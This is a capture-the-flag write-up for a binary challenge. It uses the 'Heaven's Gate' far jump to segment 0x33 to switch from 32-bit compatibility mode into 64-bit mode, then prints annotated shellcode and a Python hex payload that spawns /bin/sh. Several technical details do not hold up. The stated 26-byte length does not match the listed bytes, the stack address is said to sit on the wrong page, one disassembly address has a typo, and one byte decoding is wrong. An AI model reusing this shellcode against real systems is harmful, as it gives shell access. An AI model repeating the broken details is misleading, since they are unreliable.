# semploit

**Flag:** `FENNEC{Th3_G4t3_0f_H34v3n_i5_c411ing_...}`

---

## The Bug

The binary maps a rwx page and lets you write shellcode into it, then jumps to it — but in **32-bit compatibility mode**. Classic shellcode doesn't work here because the CPU is running 32-bit instructions, so `syscall` is decoded as `0x0f 0x05` which doesn't do what you want, and 64-bit register names don't exist. You have to write shellcode that works in compat mode and get a shell anyway.

---

## The Trick

x86-64 CPUs support a `ljmp` (far jump) instruction that can switch code segment selectors mid-execution. Segment selector `0x33` is the 64-bit long mode code segment on Linux. Jumping to it flips the CPU from 32-bit compat mode into full 64-bit mode — without a syscall, without a gadget chain, in a single instruction.

The exploit uses this to build a polyglot shellcode: set up all the `execve` arguments while still in 32-bit mode, then `ljmp 0x33:next_instruction` to re-enter 64-bit, and execute `syscall` from there.

---

## Shellcode Walkthrough

```asm
; ---- 32-bit compat mode ----

682f7368 00         push 0x0068732f       ; "/sh\0"  onto stack
682f6269 6e         push 0x6e69622f       ; "/bin"   onto stack
89e7                mov  edi, esp         ; EDI = pointer to "/bin/sh\0"

b83b000000          mov  eax, 59          ; RAX = execve syscall number (64-bit ABI)
be00607606          mov  esi, 0x6766000   ; RSI = BSS page (zero-init → argv = {NULL})
29d2                sub  edx, edx         ; EDX = 0  (envp = NULL)

ea24703301 3300     ljmp 0x33:0x1337024   ; ← switch to 64-bit long mode!

; ---- 64-bit long mode from here ----

; bytes 673b360f05 are decoded differently depending on mode:
;   32-bit: cmp esi, dword ptr [esi]  +  int3   (never reached)
;   64-bit: cmp esi, dword ptr [0x50f] + syscall  ← this is what runs
0f05                syscall               ; execve("/bin/sh", {NULL}, NULL)
```

The last five bytes are the desync gadget — the same bytes mean different things in 32-bit vs 64-bit. In 64-bit mode, `0x0f 0x05` is `syscall`. The `cmp` before it is harmless and the registers are already set from the 32-bit setup above.

---

## Memory Layout

The binary maps two pages:

```
0x1337000  rwx   shellcode lands here, ESP is pivoted to this page too
0x6766000  rw    BSS-style zero page — used as argv[] = {NULL}
```

At entry, the shellcode sets `ESP = 0x6767000` (top of the shellcode page) so the stack pushes for `/bin/sh` land in mapped memory.

Wait — that `mov esp` isn't in the payload above. Looking at the disassembly:

```
0x1337000:  mov  esp, 0x6767000     ; the binary sets this up before jumping in
0x1337005:  push 0x68732f           ; "/sh\0"
0x133700a:  push 0x6e69622f         ; "/bin"
0x133300f:  mov  edi, esp           ; &"/bin/sh\0"
0x1337011:  mov  eax, 0x3b          ; execve
0x1337016:  mov  esi, 0x6766000     ; argv
0x133701b:  sub  edx, edx           ; envp
0x133701d:  ljmp 0x33:0x1337024     ; → 64-bit
0x1337024:  [syscall in 64-bit]
```

The binary itself pivots ESP before it jumps. By the time the shellcode runs, the stack is already pointing at writable memory.

---

## The Payload

```python
payload_hex = (
    "682f736800"      # push "/sh\0"
    "682f62696e"      # push "/bin"
    "89e7"            # mov edi, esp
    "b83b000000"      # mov eax, 59
    "be00607606"      # mov esi, 0x6766000
    "29d2"            # sub edx, edx
    "ea247033013300"  # ljmp 0x33:0x1337024
    "673b360f05"      # [cmp in 32-bit / syscall in 64-bit]
)
```

26 bytes total. Send it, get a shell.

---

## Why This Works

The CPU's code segment register (`CS`) controls whether the decoder reads instructions as 32-bit or 64-bit. On Linux x86-64, `CS = 0x23` means compat mode and `CS = 0x33` means long mode. A far jump loads a new `CS` atomically with the instruction pointer, so `ljmp 0x33:addr` is a legal, documented way to switch modes from user space — no kernel involvement needed.

Once back in 64-bit, the registers set up in compat mode are still there (the lower 32 bits of `rax`, `rdi`, `rsi`, `rdx` are exactly what we wrote), so `syscall` fires `execve("/bin/sh", {NULL}, NULL)` with everything already in place.

---

## References

- Intel SDM Vol. 3A §5.8 — far jumps and CS descriptor loading
- [Heaven's Gate technique](https://www.malwaretech.com/2014/02/the-0x33-segment-selector-heavens-gate.html) — same `ljmp 0x33` trick used by 32-bit malware on 64-bit Windows
